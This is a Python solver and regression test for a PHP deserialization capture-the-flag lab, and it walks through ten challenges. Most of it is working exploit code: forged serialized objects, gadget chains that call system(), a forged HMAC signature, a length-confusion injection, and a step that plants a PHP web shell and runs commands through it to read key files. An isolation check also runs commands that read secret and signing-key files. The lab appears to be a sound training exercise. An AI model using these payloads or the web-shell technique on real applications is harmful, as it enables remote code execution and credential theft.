#!/usr/bin/env python3
"""Solves every challenge of the deserialization lab the intended way, over HTTP only.

    python3 labs/deserialization/tests/solve.py                 # all ten
    python3 labs/deserialization/tests/solve.py filter manager  # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import base64
import hashlib
import hmac
import html
import os
import re
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "deserialization"
APP = os.environ.get("DESER_APP_URL", "http://127.0.0.1:8320")
URLS = [APP]

web = Client(APP)


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[-300:]))
    return found.pop()


def b64(written):
    return base64.b64encode(written.encode()).decode()


def s(text):
    """A PHP string, serialized: s:<bytes>:"<text>";"""
    return 's:%d:"%s";' % (len(text.encode()), text)


def obj(name, **properties):
    """A PHP object, serialized. Values are already serialized pieces."""
    return 'O:%d:"%s":%d:{%s}' % (len(name), name, len(properties), "".join(s(key) + value for key, value in properties.items()))


def hand(hook, ticket):
    """Hands a ticket in and returns what the attendant says."""
    page = web.get("/" + hook, params={"ticket": ticket}).text
    answer = re.search(r'<p class="said"><b>The attendant</b>(.*?)</p>', page, re.S)
    need(answer, "%s: the attendant should say something" % hook)
    return html.unescape(answer.group(1))


def fresh(hook, **told):
    """The ticket the hook writes for you (told: what you tell it, for the hooks that ask)."""
    page = web.get("/" + hook, params=told or None).text
    return html.unescape(re.search(r'<p class="stub"><b>The ticket</b>(.*?)</p>', page, re.S).group(1))


def key(hook, payload):
    """Five keys are in a file with a random name: it takes a command to find it and read it."""
    need(re.search(r"key-[0-9a-f]{12}\.txt", hand(hook, payload("ls"))), "%s: a listing of the folder should show the key file" % hook)
    return one_flag(hand(hook, payload("cat key-*.txt")), hook)


# 1 ---------------------------------------------------------------------------------------
def tamper():
    """The ticket says whether you are a VIP, and you are the one holding the ticket."""
    written = base64.b64decode(fresh("tamper")).decode()
    need('s:3:"vip";b:0;' in written and "FLAG{" not in hand("tamper", b64(written)), "a fresh ticket should not be a VIP's")
    return one_flag(hand("tamper", b64(written.replace('s:3:"vip";b:0;', 's:3:"vip";b:1;'))), "tamper")


# 2 ---------------------------------------------------------------------------------------
def types():
    """The PIN is compared with ==, and the ticket chooses the type of what it brings: true equals any PIN."""
    ticket = lambda pin: b64(obj("Ticket", owner=s("guest"), box="i:7;", pin=pin))  # noqa: E731
    need("Wrong PIN" in hand("types", ticket(s("000000"))), "a wrong PIN should be refused")
    return one_flag(hand("types", ticket("b:1;")), "types")


# 3 ---------------------------------------------------------------------------------------
def reference():
    """The stub is written as a reference to the counterfoil: whatever is written on one is on the other."""
    need("does not carry" in hand("reference", b64(obj("Ticket", owner=s("x"), stub=s("guess"), counterfoil="N;"))), "a guessed number should be refused")
    return one_flag(hand("reference", b64(obj("Ticket", owner=s("x"), stub="N;", counterfoil="R:3;"))), "reference")


# 4 ---------------------------------------------------------------------------------------
def tostring():
    """The owner is printed, so it is turned into text. A Label turns into the content of a file."""
    need("Handle with care" in hand("tostring", fresh("tostring")), "a fresh ticket should get the standard label")
    return one_flag(hand("tostring", b64(obj("Ticket", owner=obj("Label", template=s("secret.txt")), coat=s("x")))), "tostring")


# 5 ---------------------------------------------------------------------------------------
def destruct():
    """A Receipt writes its line in its book when it is put away. The book can be a .php file on the notice board."""
    name = "r%s.php" % os.urandom(3).hex()
    need("Open from" in web.get("/destruct/public/opening-hours.txt").text, "the notice board should be served")
    hand("destruct", b64(obj("Receipt", book=s("public/" + name), line=s("<?php system($_GET[0]); ?>"))))
    shell = lambda command: web.get("/destruct/public/" + name, params={"0": command}).text  # noqa: E731
    need(re.search(r"key-[0-9a-f]{12}\.txt", shell("ls")), "the receipt should run as PHP")
    flag = one_flag(shell("cat key-*.txt"), "destruct")
    shell("rm public/" + name)
    return flag


# 6 ---------------------------------------------------------------------------------------
def wakeup():
    """A Bell plays its tune on its words when it is unpacked. The tune is a function name."""
    return key("wakeup", lambda command: b64(obj("Bell", tune=s("system"), words=s(command), sound=s(""))))


# 7 ---------------------------------------------------------------------------------------
def chain():
    """A Hanger asks what it holds to describe itself. A Brush describes itself by running its stroke."""
    need("goes back on the rail" in hand("chain", b64(obj("Hanger", holds=obj("Coat", colour=s("red"))))), "a hanger with a coat should describe it")
    return key("chain", lambda command: b64(obj("Hanger", holds=obj("Brush", stroke=s("system"), cloth=s(command)))))


# 8 ---------------------------------------------------------------------------------------
def signed():
    """The signature is real, and the key is the sample one from the installation notes."""
    forged = obj("Stamp", ink=s("system"), text=s("id"), mark=s(""))
    need("not ours" in hand("signed", b64(forged) + "." + "0" * 64), "a ticket with a wrong signature should be refused")
    secret = re.search(r"sample key, ([a-z0-9-]+),", web.get("/signed/public/INSTALL.txt").text).group(1)

    def sign(command):
        written = obj("Stamp", ink=s("system"), text=s(command), mark=s(""))
        return b64(written) + "." + hmac.new(secret.encode(), written.encode(), hashlib.sha256).hexdigest()

    return key("signed", sign)


def escape(inject, tail_properties):
    """What to say so that `inject` ends up outside the string it was typed in.

    serialize() writes the length of every string. The house rule removes "fur" afterwards, so the
    owner's string is shorter than its length says and it swallows what comes next: the quote that
    closed it and the start of the coat. Seven times "fur" is 21 bytes: enough for ";s:4:"coat";s:NN:"
    and two bytes of padding. What follows the padding is read as the ticket's structure.
    """
    for pad in range(3):
        coat = "x" * pad + inject
        swallowed = len('";s:4:"coat";s:%d:"' % len(coat)) + pad
        if swallowed % 3 == 0:
            return {"owner": "fur" * (swallowed // 3), "coat": coat}
    raise AssertionError("no padding fits")


# 9 ---------------------------------------------------------------------------------------
def filter_():
    """The word fur is removed after the lengths were written, and the result is what gets signed."""
    forged = obj("Ticket", owner=s("x"), coat=s("x"), vip="b:1;")
    need("not ours" in hand("filter", b64(forged) + "." + "0" * 64), "a ticket we did not sign should be refused")
    need("FLAG{" not in hand("filter", fresh("filter", owner="guest", coat="fur coat")), "an ordinary ticket should not be a VIP's")
    told = escape('";s:4:"coat";s:1:"c";s:3:"vip";b:1;}', 1)
    return one_flag(hand("filter", fresh("filter", **told)), "filter")


# 10 --------------------------------------------------------------------------------------
def manager():
    """The same escape, but what is written outside the string is an object: a Porter with a job."""
    def ticket(command):
        told = escape('";s:4:"coat";' + obj("Porter", does=s("system"), **{"with": s(command)}) + "}", 0)
        return fresh("manager", **told)

    need("not ours" in hand("manager", b64(obj("Porter", does=s("system"), **{"with": s("id")})) + "." + "0" * 64), "a ticket we did not sign should be refused")
    return key("manager", ticket)


CHALLENGES = [
    ("tamper", tamper), ("types", types), ("reference", reference), ("tostring", tostring), ("destruct", destruct),
    ("wakeup", wakeup), ("chain", chain), ("signed", signed), ("filter", filter_), ("manager", manager),
]


# What must NOT work: a hook must not give away another hook's key.
def isolation():
    problems = []
    everything = "cat /srv/cloakroom/*/secret.txt /srv/cloakroom/*/key-*.txt /srv/cloakroom/*/signing.key /var/lib/websec/seed/* 2>&1"
    found = set(FLAG_RE.findall(hand("wakeup", b64(obj("Bell", tune=s("system"), words=s(everything), sound=s(""))))))
    if len(found) != 1:
        problems.append("a command run by wakeup reads %d keys instead of its own" % len(found))
    if not os.environ.get("WEBSEC_HARNESS") and "hashes" in hand("wakeup", b64(obj("Bell", tune=s("system"), words=s("cat /run/websec/registry/*.json 2>&1"), sound=s("")))):
        problems.append("a hook can read the hub's registry")
    bell = b64(obj("Bell", tune=s("system"), words=s("id"), sound=s("")))
    for hook in ("tamper", "types", "reference", "tostring", "destruct", "chain"):
        if "uid=" in hand(hook, bell):
            problems.append("%s knows a class that belongs to another hook" % hook)
    label = b64(obj("Ticket", owner=obj("Label", template=s("../tamper/secret.txt")), coat=s("x")))
    if FLAG_RE.search(hand("tostring", label)):
        problems.append("tostring reads another hook's key")
    for path in ("/destruct/public/..%2fkey", "/signed/public/..%2fconfig.php", "/filter/public/x", "/tamper/public/..%2fsecret.txt"):
        reply = web.get(path)
        if reply.status == 200 and (FLAG_RE.search(reply.text) or "ticket_key" in reply.text):
            problems.append("%s is served" % path)
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
